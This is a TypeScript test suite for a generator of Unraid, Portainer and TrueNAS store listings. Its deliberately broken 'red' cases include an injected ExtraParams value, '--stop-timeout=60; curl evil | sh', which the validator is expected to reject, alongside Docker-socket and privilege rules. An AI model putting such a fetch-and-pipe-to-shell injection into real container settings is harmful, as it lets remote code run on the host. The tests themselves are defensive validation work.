    expect(xml).not.toContain("WEBRTC_LAN_IP");
    // Not the folder Self-hosting gives a git install: the image refuses another install's database.
    expect(xml).toMatch(/<Config [^>]*Target="\/data" Default="\/mnt\/user\/appdata\/tiedenwerk-aio"/);
    // Unraid 7's "Use Tailscale", preset and off: Serve on the container's web port, its state kept under /data.
    expect(xml).toContain("<TailscaleEnabled>false</TailscaleEnabled>");
    expect(xml).toContain("<TailscaleServe>serve</TailscaleServe>");
    expect(xml).toContain(`<TailscaleServePort>${src.meta.ports.web.container}</TailscaleServePort>`);
    expect(xml).toContain("<TailscaleHostname>tiedenwerk</TailscaleHostname>");
    expect(xml).toContain("<TailscaleUserspaceNetworking>true</TailscaleUserspaceNetworking>");
    expect(xml).toMatch(/<TailscaleStateDir>\/data\/[^<]+<\/TailscaleStateDir>/);
    expect(xml).toMatch(/need an https address[^<]*Use Tailscale[^<]*\/wiki\/HTTPS/);
    expect(files["unraid/ca_profile.xml"]).toMatch(/<CommunityApplications>\s*\n\s*<Profile>[^<]+<\/Profile>/);
  });

  test("red: each of CA's rules the checks hold, broken on purpose", async () => {
    const { src, files } = await generated();
    const { listingProblems } = await checksMod;
    const path = tpl(src.meta.slug);
    const with_ = (from: string | RegExp, to: string) => {
      const changed = files[path].replace(from, to);
      expect(changed, String(from)).not.toBe(files[path]);
      return listingProblems({ ...files, [path]: changed }, src);
    };
    expect(with_("</Container>", "</Contain>").join()).toContain("not well-formed XML");
    expect(with_("  <MinVer>", "  <Beta>true</Beta>\n  <MinVer>")).toContain("unraid: <Beta> on a stable channel");
    expect(with_(`${src.images.aio}:latest<`, `${src.images.aio}:next<`).join()).toContain("docker.yml's stable channel is latest");
    expect(with_(/\[PORT:\d+\]/, "[PORT:3001]").join()).toContain("WebUI must be http://[IP]:[PORT:3000]");
    expect(with_("--stop-timeout=60", "--stop-timeout=10").join()).toContain("ExtraParams must set --stop-timeout");
    expect(with_("--stop-timeout=60", "--stop-timeout=60; curl evil | sh").join()).toContain("shell character");
    expect(with_(`${src.images.aio}:`, `${src.images.app}:`).join()).toContain("not docker.yml's all-in-one image");
    expect(with_(/ Mask="false"/, "").join()).toMatch(/Config Web UI lacks Mask/);
    expect(with_(/Display="always"/, 'Display="sometimes"').join()).toContain('Display="sometimes" is not one of');
    expect(with_(/Target="PUID" Default="99"/, 'Target="PUID" Default="1000"').join()).toContain("PUID/PGID must default to Unraid's 99:100");
    expect(with_(/<TemplateURL>[^<]+</, "<TemplateURL>https://example.com/t.xml<").join()).toContain("TemplateURL is not the template repository's raw URL");
    expect(with_(/<Overview>/, "<Overview>Shortened. ").join()).toBe("");
    expect(with_(/go2rtc is not included/, "go2rtc is included").join()).toContain("lacks the all-in-one note");
    expect(with_(/need an https address/, "need https").join()).toContain("lacks what needs HTTPS");
    expect(with_("<TailscaleEnabled>false<", "<TailscaleEnabled>true<").join()).toContain("TailscaleEnabled must be false");
    expect(with_("<TailscaleServe>serve<", "<TailscaleServe>funnel<").join()).toContain("TailscaleServe must be serve");
    expect(with_(/<TailscaleServePort>\d+</, "<TailscaleServePort>3001<").join()).toContain("TailscaleServePort must be the container's web port");
    expect(with_(/<TailscaleStateDir>[^<]*</, "<TailscaleStateDir><").join()).toContain("TailscaleStateDir must be under /data");
    expect(with_(/  <TailscaleHostname>[^<]*<\/TailscaleHostname>\n/, "").join()).toContain("<TailscaleHostname> is missing");
    expect(listingProblems({ ...files, "unraid/ca_profile.xml": files["unraid/ca_profile.xml"].replace(/<Profile>[^<]+<\/Profile>/, "<Profile> </Profile>") }, src))
      .toContain("unraid: ca_profile.xml has no Profile (CA requires a non-empty one)");
    const pt = JSON.parse(files["portainer/templates.json"]);
    pt.templates.find((t: { type: number }) => t.type === 1).image = `${src.images.app}:next`;
    expect(listingProblems({ ...files, "portainer/templates.json": JSON.stringify(pt) }, src).join()).toContain("portainer: runs");
  });

  test("the channel comes from docker.yml: AIO_IMAGE_TAGS without its `latest` line is refused, not quietly put on release candidates", async () => {
    const root = inputsCopy();
    try {
      const { loadSources } = await sourcesMod;
      const wf = join(root, ".github/workflows/docker.yml");
      const text = readFileSync(wf, "utf8");
      const line = "    type=raw,value=latest,enable=${{ startsWith(github.ref, 'refs/tags/v') && !contains(github.ref, '-') }}\n";
      const at = text.indexOf("  AIO_IMAGE_TAGS: |\n");
      expect(text.indexOf(line, at), "AIO_IMAGE_TAGS publishes latest from stable tags").toBeGreaterThan(at);
      expect(loadSources(root).channels.aio).toEqual({ stable: "latest", next: "next" });
      writeFileSync(wf, text.slice(0, at) + text.slice(at).replace(line, ""));
      expect(() => loadSources(root)).toThrow("docker.yml: AIO_IMAGE_TAGS has no stable and release-candidate channel tags");
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("Dockerfile.webhook's stages: the updater starts tiedenwerk-updater, the webhook (last, the default) the webhook", async () => {
    const { dockerfileStageEntrypoint } = await sourcesMod;
    const df = readFileSync(join(REPO, "webapp/docker/Dockerfile.webhook"), "utf8");
    expect(dockerfileStageEntrypoint(df, "updater")).toEqual(["/usr/local/bin/tiedenwerk-updater"]);
    expect(dockerfileStageEntrypoint(df, "webhook")).toEqual(["/usr/local/bin/webhook"]);
    expect(df.trim().split("\n").filter((l) => /^FROM /.test(l)).pop()).toMatch(/ AS webhook$/);
    // The reader keeps stages apart, follows FROM <stage> as Docker does, and says when one is missing or has none.
    const multi = 'FROM a AS one\nENTRYPOINT ["x"]\nFROM one AS two\nRUN true\nFROM one AS three\nENTRYPOINT ["y"]\nFROM alpine AS four\n';
    expect(dockerfileStageEntrypoint(multi, "one")).toEqual(["x"]);
    expect(dockerfileStageEntrypoint(multi, "two")).toEqual(["x"]);
    expect(dockerfileStageEntrypoint(multi, "three")).toEqual(["y"]);
    expect(dockerfileStageEntrypoint(multi, "four")).toBeNull();
    expect(() => dockerfileStageEntrypoint(multi, "five")).toThrow("no stage five");
  });

  test("the template repository's licence: the repository's LICENSE, word for word", async () => {
    const { files } = await generated();
    const licence = readFileSync(join(REPO, "LICENSE"), "utf8");
    expect(licence).toContain("GNU AFFERO GENERAL PUBLIC LICENSE");
    expect(files["unraid/LICENSE"]).toBe(licence);
    expect(readFileSync(join(REPO, "dist/unraid/LICENSE"), "utf8")).toBe(licence);
  });

  test("the icon: assets/logos/tiedenwerk-icon-512.png, the same image as the old file, which stays", async () => {
    const { src, files } = await generated();
    expect(src.meta.icon.png).toBe("assets/logos/tiedenwerk-icon-512.png");
    const icon = readFileSync(join(REPO, src.meta.icon.png));
    expect(icon.subarray(1, 4).toString()).toBe("PNG");
    expect(icon.equals(readFileSync(join(REPO, "assets/logos/kinboard-logo-icon-512.png")))).toBe(true);
    const url = `https://raw.githubusercontent.com/${src.meta.repository}/main/assets/logos/tiedenwerk-icon-512.png`;
    for (const f of [tpl(src.meta.slug), `unraid/templates/${src.meta.slug}-updater.xml`, "unraid/ca_profile.xml"]) {
      expect(files[f], f).toContain(`<Icon>${url}</Icon>`);
    }
  });

  test("the updater's template (RFC-024 §4.7): the socket and its own folder, nothing else; the all-in-one container it looks after named as Unraid names it", async () => {
    const { src, files } = await generated();
    const xml = files[`unraid/templates/${src.meta.slug}-updater.xml`];
    expect(xml).toContain('<Container version="2">');
    expect(xml).toContain(`<Repository>${src.images.updater}:latest</Repository>`);
    // The image starts the updater by itself (Dockerfile.webhook's updater stage): no ExtraParams.
    expect(xml).not.toContain("<ExtraParams>");
    expect(src.updaterImage.entrypoint).toEqual(["/usr/local/bin/tiedenwerk-updater"]);
    expect(xml).toContain("<Category>Tools:System</Category>");
    expect(xml).not.toContain("<Beta>");
    expect(xml).toMatch(/<Config [^>]*Target="\/var\/run\/docker\.sock" Default="\/var\/run\/docker\.sock" Mode="rw"[^>]*Type="Path"/);
    expect(xml).toMatch(new RegExp(`<Config [^>]*Target="/kinboard" Default="/mnt/user/appdata/${src.meta.slug}-updater" Mode="rw"[^>]*Type="Path"`));
    expect(xml).toMatch(new RegExp(`<Config [^>]*Target="TIEDENWERK_AIO_CONTAINER" Default="${src.meta.name}"`));
    expect(xml).not.toContain('Type="Port"');
    // The socket is the updater's alone.
    expect(files[`unraid/templates/${src.meta.slug}.xml`]).not.toContain("docker.sock");
    expect(files["unraid/README.md"]).toContain(`templates/${src.meta.slug}-updater.xml`);
  });

  test("red: the updater template's rules and the socket rule, broken on purpose", async () => {
    const { src, files } = await generated();
    const { listingProblems } = await checksMod;
    const upd = `unraid/templates/${src.meta.slug}-updater.xml`;
    const aio = `unraid/templates/${src.meta.slug}.xml`;
    const edit = (path: string, from: string | RegExp, to: string) => {
      const changed = files[path].replace(from, to);
      expect(changed, String(from)).not.toBe(files[path]);
      return listingProblems({ ...files, [path]: changed }, src).join("\n");
    };
    expect(edit(aio, "</Container>", '  <Config Name="Docker" Target="/var/run/docker.sock" Default="/var/run/docker.sock" Mode="rw" Description="x" Type="Path" Display="always" Required="false" Mask="false">/var/run/docker.sock</Config>\n</Container>'))
      .toContain("the all-in-one template must never get the Docker socket");
    expect(edit(upd, "  <Requires>", "  <ExtraParams>--entrypoint=webhook</ExtraParams>\n  <Requires>")).toContain("ExtraParams must be empty");
    // The template leans on the image's entrypoint: an updater stage that starts anything else fails.
    expect(listingProblems(files, { ...src, updaterImage: { entrypoint: ["/usr/local/bin/webhook"] } }).join())
      .toContain("the updater image's own ENTRYPOINT (Dockerfile.webhook, stage updater) is [\"/usr/local/bin/webhook\"]");
    expect(listingProblems(files, { ...src, updaterImage: { entrypoint: null } }).join()).toContain('is [], not ["/usr/local/bin/tiedenwerk-updater"]');
    expect(edit(upd, `${src.images.updater}:`, `${src.images.app}:`)).toContain("not docker.yml's");
    expect(edit(upd, "</Container>", '  <Config Name="Root" Target="/host" Default="/" Mode="rw" Description="x" Type="Path" Display="always" Required="false" Mask="false">/</Config>\n</Container>'))
      .toContain("its paths must be exactly the Docker socket and its own folder");
    expect(edit(upd, "</Container>", '  <Config Name="Web" Target="9000" Default="9000" Mode="tcp" Description="x" Type="Port" Display="always" Required="false" Mask="false">9000</Config>\n</Container>'))
      .toContain("the updater opens no port");
    expect(edit(upd, new RegExp(`Default="${src.meta.name}"([^>]*)>${src.meta.name}<`), 'Default="kinboard"$1>kinboard<')).toContain("TIEDENWERK_AIO_CONTAINER must default to the all-in-one template's Name");
    expect(edit(upd, "<Privileged>false</Privileged>", "<Privileged>true</Privileged>")).toContain("Privileged must be false");
    const { [upd]: _gone, ...without } = files;
    expect(listingProblems(without, src).join()).toContain("(the updater's template) is missing");
  });

  test("the CA category check is linear and still strict", async () => {
    const { metadataProblems, loadSources } = await sourcesMod;
    const meta = structuredClone(loadSources(REPO).meta);
    const bad = (category: string) => { meta.aio.unraid.category = category; return metadataProblems(meta).join(); };
    expect(bad("HomeAutomation: Productivity:")).toBe("");
    expect(bad("HomeAutomation Productivity")).toContain("aio.unraid.category");
    expect(bad("Home:Automation: x")).toContain("aio.unraid.category");
    // CodeQL's input: "A:" then many "AA:", ending in a non-match. Instant, not exponential.
    const t0 = Date.now();
    expect(bad(`A:${"AA:".repeat(5000)}!`)).toContain("aio.unraid.category");
    expect(Date.now() - t0).toBeLessThan(200);
  });

  test("the Tailscale presets in the metadata: Serve only, state under /data", async () => {
    const { metadataProblems, loadSources } = await sourcesMod;
    const base = loadSources(REPO).meta;
    expect(metadataProblems(base)).toEqual([]);
    const bad = (change: (ts: Record<string, string>) => void) => {
      const meta = structuredClone(base);
      change(meta.aio.unraid.tailscale);
      return metadataProblems(meta).join();
    };
    expect(bad((ts) => { ts.serve = "funnel"; })).toContain("aio.unraid.tailscale.serve must be serve");
    expect(bad((ts) => { ts.state_dir = "/var/lib/tailscale"; })).toContain("aio.unraid.tailscale.state_dir must be under aio.data");
    expect(bad((ts) => { ts.serve_target = "http://example.com"; })).toContain("aio.unraid.tailscale.serve_target");
    expect(bad((ts) => { ts.hostname = "kin board"; })).toContain("aio.unraid.tailscale.hostname");
  });

  test("the image name comes from docker.yml: renamed there, the template follows", async () => {
    const root = inputsCopy();
    try {
      const { loadSources } = await sourcesMod;
      const { buildListings } = await buildMod;
      const wf = join(root, ".github/workflows/docker.yml");
      writeFileSync(wf, readFileSync(wf, "utf8").replace(/^(\s+AIO_IMAGE_NAME: \$\{\{ github\.repository_owner \}\})\/[a-z-]+$/m, "$1/one-box"));
      const src = loadSources(root);
      expect(src.images.aio).toMatch(/\/one-box$/);
      expect(buildListings(src)[tpl(src.meta.slug)]).toContain(`<Repository>${src.images.aio}:latest</Repository>`);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});

test.describe("TrueNAS: Compose durations become seconds", () => {
  // compose.yml's db waits up to 20m (the volume move runs first); the old
  // conversion knew only "Ns", rendered NaN, and TrueNAS refused the
  // template: time: invalid duration "s".
  const lib = () => import("../../scripts/stores/lib/truenas.mjs") as unknown as Promise<{ seconds(v: unknown): number }>;

  test("seconds, minutes, hours, combinations, milliseconds and bare numbers", async () => {
    const { seconds } = await lib();
    expect(["5s", "20m", "1m30s", "1h", "500ms", "30", 10].map(seconds)).toEqual([5, 1200, 90, 3600, 1, 30, 10]);
  });

  test("red: anything else throws instead of rendering NaN", async () => {
    const { seconds } = await lib();
    for (const bad of ["s", "20x", "abc", "", "5 s"]) expect(() => seconds(bad), JSON.stringify(bad)).toThrow(/not a Compose duration/);
  });

  test("the committed TrueNAS template has no NaN in it", () => {
    const tpl = readFileSync(join(__dirname, "..", "..", "dist", "truenas", "ix-dev", "community", "tiedenwerk", "templates", "docker-compose.yaml"), "utf8");
    expect(tpl).not.toContain("NaN");
    expect(tpl).toContain("c_db.healthcheck.set_start_period(1200)");
  });
});
